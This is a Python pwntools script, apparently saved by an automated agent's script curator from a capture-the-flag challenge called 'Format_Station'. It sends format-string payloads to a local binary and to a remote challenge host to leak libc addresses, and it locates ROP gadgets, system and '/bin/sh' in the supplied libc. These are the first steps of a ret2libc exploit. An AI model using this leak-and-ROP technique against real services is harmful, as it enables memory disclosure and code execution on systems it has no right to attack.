# Auto-curated by CHYing-agent ScriptCurator
# Origin challenge: pwn_Pwn_02.Format_Station_格式化空间站
# Source: poc_20260523_140314.py
# Language: python
# Score: 5
# Reasons: 脚本扩展名可执行; 包含可复用解题关键词: decode, extract; 使用常见 CTF 编程/攻击库或接口; 包含当前题目的目标地址，复用性降低
# Curated at: 2026-05-29T15:49:19+08:00
# Digest: 5826106e2639

from pwn import *
context.log_level='error'
libc=ELF('extracted_zip/libc.so.6')
print('provided libc version:')
import subprocess
print(subprocess.run(['strings','-a','extracted_zip/libc.so.6'],stdout=subprocess.PIPE,text=True,errors='ignore').stdout.split('GNU C Library')[1][:100] if 'GNU C Library' in subprocess.run(['strings','-a','extracted_zip/libc.so.6'],stdout=subprocess.PIPE,text=True,errors='ignore').stdout else 'no version')
# local leak with system libc offset
io=process('extracted_zip/format_station')
pid=io.pid
io.recvuntil(b'Send your format beacon:')
io.sendline(b'%1$p.%9$p')
out=io.recvuntil(b'Send your access packet:',timeout=2).decode(errors='ignore')
base=None
for line in open(f'/proc/{pid}/maps'):
    if '/libc.so.6' in line and line.split()[2]=='00000000':
        base=int(line.split('-')[0],16); break
print('local_out',out.strip())
leak=int(out.split('\n')[1].split('.')[1],16)
print('system libc leak-base offset',hex(leak-base))
io.close()
# gadgets in provided libc
rop=ROP(libc)
for spec in [['pop rdi','ret'], ['ret']]:
    g=rop.find_gadget(spec)
    print(spec, hex(g.address) if g else None)
print('system',hex(libc.symbols['system']),'binsh',hex(next(libc.search(b'/bin/sh'))))
# try remote leak
io=remote('<TARGET_HOST>',33987,timeout=5)
print(io.recvuntil(b'Send your format beacon:',timeout=5).decode(errors='ignore'))
io.sendline(b'%1$p.%9$p.%11$p.%13$p')
out=io.recvuntil(b'Send your access packet:',timeout=5).decode(errors='ignore')
print('remote_out',out)
io.close()